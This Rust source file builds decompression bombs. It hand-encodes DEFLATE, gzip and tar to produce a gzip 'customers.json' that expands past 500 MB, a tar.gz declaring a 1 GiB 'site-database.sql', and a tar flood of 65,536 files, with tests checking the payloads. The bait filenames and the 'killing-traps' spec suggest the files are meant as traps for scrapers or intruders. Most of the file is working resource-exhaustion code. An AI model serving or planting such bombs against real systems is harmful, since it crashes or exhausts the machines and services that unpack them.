//! spec: openspec/changes/killing-traps/specs/killing-traps/spec.md

use std::sync::LazyLock;

const CRC_POLY: u32 = 0xEDB8_8320;
const MEMORY_MATCHES: u32 = 2_000_000;
const TARBOMB_FILE_SIZE: u64 = 1_073_741_824;
const FLOOD_FILES: u32 = 65_536;
const ZERO_BLOCK: [u8; 1024] = [0; 1024];

const LENGTH_BASE: [u16; 29] = [
    3, 4, 5, 6, 7, 8, 9, 10, 11, 13, 15, 17, 19, 23, 27, 31, 35, 43, 51, 59, 67, 83, 99, 115, 131,
    163, 195, 227, 258,
];
const LENGTH_EXTRA: [u8; 29] = [
    0, 0, 0, 0, 0, 0, 0, 0, 1, 1, 1, 1, 2, 2, 2, 2, 3, 3, 3, 3, 4, 4, 4, 4, 5, 5, 5, 5, 0,
];
const DISTANCE_BASE: [u16; 30] = [
    1, 2, 3, 4, 5, 7, 9, 13, 17, 25, 33, 49, 65, 97, 129, 193, 257, 385, 513, 769, 1025, 1537,
    2049, 3073, 4097, 6145, 8193, 12289, 16385, 24577,
];
const DISTANCE_EXTRA: [u8; 30] = [
    0, 0, 0, 0, 1, 1, 2, 2, 3, 3, 4, 4, 5, 5, 6, 6, 7, 7, 8, 8, 9, 9, 10, 10, 11, 11, 12, 12, 13,
    13,
];

static CRC_TABLE: LazyLock<[u32; 256]> = LazyLock::new(build_crc_table);

fn build_crc_table() -> [u32; 256] {
    let mut table = [0_u32; 256];
    for (index, slot) in table.iter_mut().enumerate() {
        let mut crc = u32::try_from(index).unwrap_or(0);
        for _ in 0..8 {
            crc = if crc & 1 == 1 {
                crc.checked_shr(1).unwrap_or(0) ^ CRC_POLY
            } else {
                crc.checked_shr(1).unwrap_or(0)
            };
        }
        *slot = crc;
    }
    table
}

pub fn crc32_append(previous: u32, data: &[u8]) -> u32 {
    let table: &[u32; 256] = &CRC_TABLE;
    let mut crc = !previous;
    for byte in data {
        let mixed = crc ^ u32::from(*byte);
        let index = usize::try_from(mixed & 0xff).unwrap_or(0);
        let entry = table.get(index).copied().unwrap_or(0);
        crc = entry ^ crc.checked_shr(8).unwrap_or(0);
    }
    !crc
}

pub fn crc32(data: &[u8]) -> u32 {
    crc32_append(0, data)
}

fn gf2_matrix_times(matrix: &[u32; 32], vector: u32) -> u32 {
    let mut sum = 0_u32;
    let mut bits = vector;
    let mut index = 0_usize;
    while bits != 0 {
        if bits & 1 == 1
            && let Some(row) = matrix.get(index)
        {
            sum ^= *row;
        }
        bits = bits.checked_shr(1).unwrap_or(0);
        index = index.saturating_add(1);
    }
    sum
}

fn gf2_matrix_square(matrix: &[u32; 32]) -> [u32; 32] {
    let mut out = [0_u32; 32];
    for (index, slot) in out.iter_mut().enumerate() {
        let row = matrix.get(index).copied().unwrap_or(0);
        *slot = gf2_matrix_times(matrix, row);
    }
    out
}

fn zero_bit_operator() -> [u32; 32] {
    let mut operator = [0_u32; 32];
    if let Some(first) = operator.get_mut(0) {
        *first = CRC_POLY;
    }
    let mut row = 1_u32;
    for slot in operator.iter_mut().skip(1) {
        *slot = row;
        row = row.wrapping_shl(1);
    }
    operator
}

pub fn crc32_combine(crc1: u32, crc2: u32, len2: u64) -> u32 {
    if len2 == 0 {
        return crc1;
    }
    let one_bit = zero_bit_operator();
    let two_bits = gf2_matrix_square(&one_bit);
    let mut odd = gf2_matrix_square(&two_bits);
    let mut crc = crc1;
    let mut remaining = len2;
    loop {
        let even = gf2_matrix_square(&odd);
        if remaining & 1 == 1 {
            crc = gf2_matrix_times(&even, crc);
        }
        remaining = remaining.checked_shr(1).unwrap_or(0);
        if remaining == 0 {
            break;
        }
        odd = gf2_matrix_square(&even);
        if remaining & 1 == 1 {
            crc = gf2_matrix_times(&odd, crc);
        }
        remaining = remaining.checked_shr(1).unwrap_or(0);
        if remaining == 0 {
            break;
        }
    }
    crc ^ crc2
}

pub fn crc32_repeat(block: &[u8], count: u64) -> u32 {
    let block_len = u64::try_from(block.len()).unwrap_or(0);
    let mut result = 0_u32;
    let mut power_crc = crc32(block);
    let mut power_len = block_len;
    let mut remaining = count;
    while remaining != 0 {
        if remaining & 1 == 1 {
            result = crc32_combine(result, power_crc, power_len);
        }
        remaining = remaining.checked_shr(1).unwrap_or(0);
        if remaining != 0 {
            power_crc = crc32_combine(power_crc, power_crc, power_len);
            power_len = power_len.saturating_mul(2);
        }
    }
    result
}

struct BitWriter {
    out: Vec<u8>,
    current: u8,
    filled: u8,
}

impl BitWriter {
    fn new(capacity: usize) -> Self {
        Self {
            out: Vec::with_capacity(capacity),
            current: 0,
            filled: 0,
        }
    }

    fn push_bit(&mut self, bit: bool) {
        if bit {
            let mask = 1_u8.checked_shl(u32::from(self.filled)).unwrap_or(0);
            self.current |= mask;
        }
        self.filled = self.filled.saturating_add(1);
        if self.filled == 8 {
            self.out.push(self.current);
            self.current = 0;
            self.filled = 0;
        }
    }

    fn push_bits(&mut self, value: u32, count: u32) {
        for index in 0..count {
            let bit = (value.checked_shr(index).unwrap_or(0)) & 1 == 1;
            self.push_bit(bit);
        }
    }

    fn push_code(&mut self, code: u32, count: u32) {
        for offset in 0..count {
            let shift = count.saturating_sub(1).saturating_sub(offset);
            let bit = (code.checked_shr(shift).unwrap_or(0)) & 1 == 1;
            self.push_bit(bit);
        }
    }

    fn align(&mut self) {
        if self.filled != 0 {
            self.out.push(self.current);
            self.current = 0;
            self.filled = 0;
        }
    }

    fn stored_block(&mut self, final_block: bool, data: &[u8]) {
        self.push_bit(final_block);
        self.push_bits(0, 2);
        self.align();
        let length = u16::try_from(data.len()).unwrap_or(0);
        let inverted = !length;
        self.out.extend_from_slice(&length.to_le_bytes());
        self.out.extend_from_slice(&inverted.to_le_bytes());
        self.out.extend_from_slice(data);
    }

    fn finish(mut self) -> Vec<u8> {
        self.align();
        self.out
    }
}

fn stored_data(writer: &mut BitWriter, data: &[u8], final_block: bool) {
    if data.is_empty() {
        writer.stored_block(final_block, &[]);
        return;
    }
    let mut offset = 0_usize;
    let total = data.len();
    while offset < total {
        let end = offset.saturating_add(usize::from(u16::MAX)).min(total);
        let chunk = data.get(offset..end).unwrap_or(&[]);
        let last = end == total;
        writer.stored_block(final_block && last, chunk);
        offset = end;
    }
}

fn repeat_matches(writer: &mut BitWriter, distance_code: u16, matches: u32) {
    const CODE_ORDER: [u32; 18] = [16, 17, 18, 0, 8, 7, 9, 6, 10, 5, 11, 4, 12, 3, 13, 2, 14, 1];
    writer.push_bit(false);
    writer.push_bits(2, 2);
    writer.push_bits(29, 5);
    writer.push_bits(u32::from(distance_code), 5);
    writer.push_bits(14, 4);
    for symbol in CODE_ORDER {
        let length = u32::from(symbol == 0 || symbol == 1);
        writer.push_bits(length, 3);
    }
    for symbol in 0..286_u32 {
        let length = u32::from(symbol == 256 || symbol == 285);
        writer.push_code(length, 1);
    }
    for index in 0..=distance_code {
        let length = u32::from(index == distance_code);
        writer.push_code(length, 1);
    }
    for _ in 0..matches {
        writer.push_code(1, 1);
        writer.push_code(0, 1);
    }
    writer.push_code(0, 1);
}

fn gzip_frame(deflate: &[u8], crc: u32, size: u64, filename: &str) -> Vec<u8> {
    let capacity = deflate
        .len()
        .saturating_add(filename.len())
        .saturating_add(32);
    let mut out = Vec::with_capacity(capacity);
    out.extend_from_slice(&[0x1f, 0x8b, 0x08, 0x08, 0, 0, 0, 0, 0, 3]);
    out.extend_from_slice(filename.as_bytes());
    out.push(0);
    out.extend_from_slice(deflate);
    out.extend_from_slice(&crc.to_le_bytes());
    let size_bytes = size.to_le_bytes();
    let default = [0_u8; 4];
    let low = size_bytes.get(..4).unwrap_or(&default);
    out.extend_from_slice(low);
    out
}

fn put(header: &mut [u8; 512], offset: usize, value: &[u8], width: usize) {
    let end = offset.saturating_add(width).min(512);
    let width = end.saturating_sub(offset);
    let Some(slot) = header.get_mut(offset..end) else {
        return;
    };
    slot.fill(0);
    let take = value.len().min(width);
    if let (Some(destination), Some(source)) = (slot.get_mut(..take), value.get(..take)) {
        destination.copy_from_slice(source);
    }
}

pub fn tar_header(name: &str, size: u64, mode: u32) -> [u8; 512] {
    let mut header = [0_u8; 512];
    put(&mut header, 0, name.as_bytes(), 100);
    put(&mut header, 100, format!("{mode:07o}\0").as_bytes(), 8);
    put(&mut header, 108, b"0000000\0", 8);
    put(&mut header, 116, b"0000000\0", 8);
    put(&mut header, 124, format!("{size:011o}\0").as_bytes(), 12);
    put(&mut header, 136, b"00000000000\0", 12);
    put(&mut header, 148, b"        ", 8);
    put(&mut header, 156, b"0", 1);
    put(&mut header, 257, b"ustar\0", 6);
    put(&mut header, 263, b"00", 2);
    let checksum = header
        .iter()
        .fold(0_u32, |sum, byte| sum.saturating_add(u32::from(*byte)));
    put(&mut header, 148, format!("{checksum:06o}\0 ").as_bytes(), 8);
    header
}

pub fn append_tar_entry(out: &mut Vec<u8>, name: &str, content: &[u8], mode: u32) {
    let size = u64::try_from(content.len()).unwrap_or(0);
    let header = tar_header(name, size, mode);
    out.extend_from_slice(&header);
    out.extend_from_slice(content);
    let remainder = content.len().checked_rem(512).unwrap_or(0);
    if remainder != 0 {
        let padding = 512_usize.saturating_sub(remainder);
        out.resize(out.len().saturating_add(padding), 0);
    }
}

pub fn gzip_stored(raw: &[u8], filename: &str) -> Vec<u8> {
    let mut writer = BitWriter::new(raw.len().saturating_add(64));
    stored_data(&mut writer, raw, true);
    let deflate = writer.finish();
    let size = u64::try_from(raw.len()).unwrap_or(0);
    gzip_frame(&deflate, crc32(raw), size, filename)
}

fn memory_bomb_bytes(matches: u32) -> Vec<u8> {
    let capacity = usize::try_from(matches)
        .unwrap_or(0)
        .checked_div(4)
        .unwrap_or(0)
        .saturating_add(1024);
    let mut writer = BitWriter::new(capacity);
    writer.stored_block(false, b"[0,");
    repeat_matches(&mut writer, 1, matches);
    writer.stored_block(true, b"0]");
    let deflate = writer.finish();
    let pattern_count = u64::from(matches).saturating_mul(129).saturating_add(1);
    let pattern_len = pattern_count.saturating_mul(2);
    let crc = crc32_combine(crc32(b"["), crc32_repeat(b"0,", pattern_count), pattern_len);
    let crc = crc32_append(crc, b"0]");
    let size = u64::from(matches).saturating_mul(258).saturating_add(5);
    gzip_frame(&deflate, crc, size, "customers.json")
}

pub fn memory_bomb() -> &'static [u8] {
    static BOMB: LazyLock<Vec<u8>> = LazyLock::new(|| memory_bomb_bytes(MEMORY_MATCHES));
    BOMB.as_slice()
}

fn tarbomb_bytes() -> Vec<u8> {
    let matches = TARBOMB_FILE_SIZE.checked_div(258).unwrap_or(0);
    let remainder = TARBOMB_FILE_SIZE.checked_rem(258).unwrap_or(0);
    let header = tar_header("backups/site-database.sql", TARBOMB_FILE_SIZE, 0o644);
    let mut writer = BitWriter::new(1_100_000);
    writer.stored_block(false, &header);
    let match_count = u32::try_from(matches).unwrap_or(0);
    repeat_matches(&mut writer, 0, match_count);
    let suffix_len = usize::try_from(remainder)
        .unwrap_or(0)
        .saturating_add(ZERO_BLOCK.len());
    let suffix = vec![0_u8; suffix_len];
    writer.stored_block(true, &suffix);
    let deflate = writer.finish();
    let zeros_len = TARBOMB_FILE_SIZE.saturating_add(1024);
    let zero_blocks = zeros_len.checked_div(1024).unwrap_or(0);
    let zero_crc = crc32_repeat(&ZERO_BLOCK, zero_blocks);
    let crc = crc32_combine(crc32(&header), zero_crc, zeros_len);
    let size = u64::try_from(header.len())
        .unwrap_or(0)
        .saturating_add(zeros_len);
    gzip_frame(&deflate, crc, size, "backups.tar")
}

pub fn tarbomb() -> &'static [u8] {
    static BOMB: LazyLock<Vec<u8>> = LazyLock::new(tarbomb_bytes);
    BOMB.as_slice()
}

fn fixed_literal(writer: &mut BitWriter, byte: u8) {
    fixed_symbol(writer, u32::from(byte));
}

fn fixed_symbol(writer: &mut BitWriter, symbol: u32) {
    match symbol {
        0..=143 => writer.push_code(symbol.saturating_add(0x30), 8),
        144..=255 => writer.push_code(symbol.saturating_sub(144).saturating_add(0x190), 9),
        256..=279 => writer.push_code(symbol.saturating_sub(256), 7),
        280..=287 => writer.push_code(symbol.saturating_sub(280).saturating_add(0xC0), 8),
        _ => {}
    }
}

fn length_code(length: usize) -> (u32, u32, u32) {
    let mut index = LENGTH_BASE.len().saturating_sub(1);
    while index > 0 {
        let base = LENGTH_BASE.get(index).copied().unwrap_or(0);
        if usize::from(base) <= length {
            break;
        }
        index = index.saturating_sub(1);
    }
    let base = LENGTH_BASE.get(index).copied().unwrap_or(3);
    let extra_bits = LENGTH_EXTRA.get(index).copied().unwrap_or(0);
    let extra = u32::try_from(length.saturating_sub(usize::from(base))).unwrap_or(0);
    let symbol = 257_u32.saturating_add(u32::try_from(index).unwrap_or(0));
    (symbol, extra, u32::from(extra_bits))
}

fn distance_code(distance: usize) -> (u32, u32, u32) {
    let mut index = DISTANCE_BASE.len().saturating_sub(1);
    while index > 0 {
        let base = DISTANCE_BASE.get(index).copied().unwrap_or(0);
        if usize::from(base) <= distance {
            break;
        }
        index = index.saturating_sub(1);
    }
    let base = DISTANCE_BASE.get(index).copied().unwrap_or(1);
    let extra_bits = DISTANCE_EXTRA.get(index).copied().unwrap_or(0);
    let extra = u32::try_from(distance.saturating_sub(usize::from(base))).unwrap_or(0);
    (
        u32::try_from(index).unwrap_or(0),
        extra,
        u32::from(extra_bits),
    )
}

fn fixed_match(writer: &mut BitWriter, length: usize, distance: usize) {
    let (symbol, extra, extra_bits) = length_code(length);
    fixed_symbol(writer, symbol);
    if extra_bits > 0 {
        writer.push_bits(extra, extra_bits);
    }
    let (distance_symbol, distance_extra, distance_bits) = distance_code(distance);
    writer.push_code(distance_symbol, 5);
    if distance_bits > 0 {
        writer.push_bits(distance_extra, distance_bits);
    }
}

fn equal_run(previous: &[u8; 512], current: &[u8; 512], start: usize) -> usize {
    let mut run = 0_usize;
    while run < 258 {
        let position = start.saturating_add(run);
        if position >= 512 {
            break;
        }
        let before = previous.get(position).copied();
        let after = current.get(position).copied();
        if before != after || before.is_none() {
            break;
        }
        run = run.saturating_add(1);
    }
    run
}

fn write_header_diff(writer: &mut BitWriter, previous: &[u8; 512], current: &[u8; 512]) {
    let mut index = 0_usize;
    while index < 512 {
        let byte = current.get(index).copied().unwrap_or(0);
        if previous.get(index).copied() == Some(byte) {
            let run = equal_run(previous, current, index);
            if run >= 3 {
                fixed_match(writer, run, 512);
                index = index.saturating_add(run);
                continue;
            }
        }
        fixed_literal(writer, byte);
        index = index.saturating_add(1);
    }
}

fn file_flood_bytes() -> Vec<u8> {
    let capacity = usize::try_from(FLOOD_FILES)
        .unwrap_or(0)
        .saturating_mul(24)
        .saturating_add(1024);
    let mut writer = BitWriter::new(capacity);
    writer.push_bit(false);
    writer.push_bits(1, 2);
    let mut crc = 0_u32;
    let mut previous: Option<[u8; 512]> = None;
    for index in 0..FLOOD_FILES {
        let header = tar_header(&format!("uploads/batch-{index:05}.dat"), 0, 0o644);
        crc = crc32_append(crc, &header);
        match &previous {
            Some(prev) => write_header_diff(&mut writer, prev, &header),
            None => {
                for byte in &header {
                    fixed_literal(&mut writer, *byte);
                }
            }
        }
        previous = Some(header);
    }
    fixed_symbol(&mut writer, 256);
    writer.stored_block(true, &ZERO_BLOCK);
    crc = crc32_append(crc, &ZERO_BLOCK);
    let raw_size = u64::from(FLOOD_FILES)
        .saturating_mul(512)
        .saturating_add(1024);
    gzip_frame(&writer.finish(), crc, raw_size, "uploads.tar")
}

pub fn file_flood() -> &'static [u8] {
    static BOMB: LazyLock<Vec<u8>> = LazyLock::new(file_flood_bytes);
    BOMB.as_slice()
}

#[cfg(test)]
mod tests {
    use super::{
        FLOOD_FILES, MEMORY_MATCHES, TARBOMB_FILE_SIZE, crc32, crc32_append, crc32_combine,
        crc32_repeat, file_flood, gzip_stored, memory_bomb, tar_header, tarbomb,
    };

    fn memory_raw_crc() -> u32 {
        let patterns = u64::from(MEMORY_MATCHES)
            .saturating_mul(129)
            .saturating_add(1);
        let crc = crc32_combine(
            crc32(b"["),
            crc32_repeat(b"0,", patterns),
            patterns.saturating_mul(2),
        );
        crc32_append(crc, b"0]")
    }

    #[test]
    fn crc_matches_known_vectors() {
        assert_eq!(crc32(b"123456789"), 0xcbf4_3926);
        assert_eq!(crc32_append(crc32(b"1234"), b"56789"), crc32(b"123456789"));
        assert_eq!(
            crc32_combine(crc32(b"1234"), crc32(b"56789"), 5),
            crc32(b"123456789")
        );
        assert_eq!(crc32_repeat(b"ab", 3), crc32(b"ababab"));
        assert_eq!(crc32_repeat(&[0_u8; 1024], 4), crc32(&[0_u8; 4096]));
    }

    #[test]
    fn gzip_stored_frame_is_well_formed() {
        let raw = b"hello";
        let frame = gzip_stored(raw, "hello.txt");
        assert_eq!(&frame[..3], &[0x1f, 0x8b, 0x08]);
        assert_eq!(frame[3], 0x08);
        assert!(frame.windows(10).any(|window| window == b"hello.txt\0"));
        let trailer = frame.len() - 8;
        assert_eq!(&frame[trailer..trailer + 4], &crc32(raw).to_le_bytes());
        assert_eq!(&frame[trailer + 4..], &5_u32.to_le_bytes());
    }

    #[test]
    fn gzip_stored_splits_large_frames() {
        let raw = vec![7_u8; 70_000];
        let frame = gzip_stored(&raw, "big.bin");
        assert!(frame.len() > raw.len());
        let trailer = frame.len() - 8;
        assert_eq!(&frame[trailer..trailer + 4], &crc32(&raw).to_le_bytes());
        assert_eq!(
            &frame[trailer + 4..],
            &u32::try_from(raw.len()).unwrap().to_le_bytes()
        );
    }

    #[test]
    fn tar_header_sets_ustar_and_checksum() {
        let header = tar_header("uploads/batch-00000.dat", 0, 0o644);
        assert_eq!(&header[257..262], b"ustar");
        assert_eq!(&header[100..108], b"0000644\0");
        let stored = header[148..156].to_vec();
        let mut copy = header;
        copy[148..156].fill(b' ');
        let sum: u32 = copy.iter().map(|byte| u32::from(*byte)).sum();
        assert_eq!(stored, format!("{sum:06o}\0 ").as_bytes());
        let huge = tar_header("backups/site-database.sql", TARBOMB_FILE_SIZE, 0o644);
        assert_eq!(&huge[124..136], b"10000000000\0");
    }

    #[test]
    fn memory_bomb_is_bounded_and_declares_its_size() {
        let bomb = memory_bomb();
        assert_eq!(&bomb[..3], &[0x1f, 0x8b, 0x08]);
        assert!(bomb.len() <= 1_048_576);
        let raw = u64::from(MEMORY_MATCHES) * 258 + 5;
        assert!(raw > 400 * 1024 * 1024);
        let trailer = bomb.len() - 8;
        assert_eq!(&bomb[trailer..trailer + 4], &memory_raw_crc().to_le_bytes());
        assert_eq!(
            &bomb[trailer + 4..],
            &u32::try_from(raw).unwrap().to_le_bytes()
        );
        assert!(bomb.len() > 400_000);
    }

    #[test]
    fn tarbomb_is_bounded_and_declares_its_size() {
        let bomb = tarbomb();
        assert_eq!(&bomb[..3], &[0x1f, 0x8b, 0x08]);
        assert!(bomb.len() <= 2_000_000);
        let raw = TARBOMB_FILE_SIZE + 1024 + 512;
        let trailer = bomb.len() - 8;
        assert_eq!(
            &bomb[trailer + 4..],
            &u32::try_from(raw).unwrap().to_le_bytes()
        );
        assert!(bomb.len() > 500_000);
    }

    #[test]
    fn file_flood_is_bounded_and_declares_its_size() {
        let bomb = file_flood();
        assert_eq!(&bomb[..3], &[0x1f, 0x8b, 0x08]);
        assert!(bomb.len() <= 3_000_000);
        let raw = u64::from(FLOOD_FILES) * 512 + 1024;
        let trailer = bomb.len() - 8;
        assert_eq!(
            &bomb[trailer + 4..],
            &u32::try_from(raw).unwrap().to_le_bytes()
        );
        assert!(bomb.len() > 100_000);
    }
}
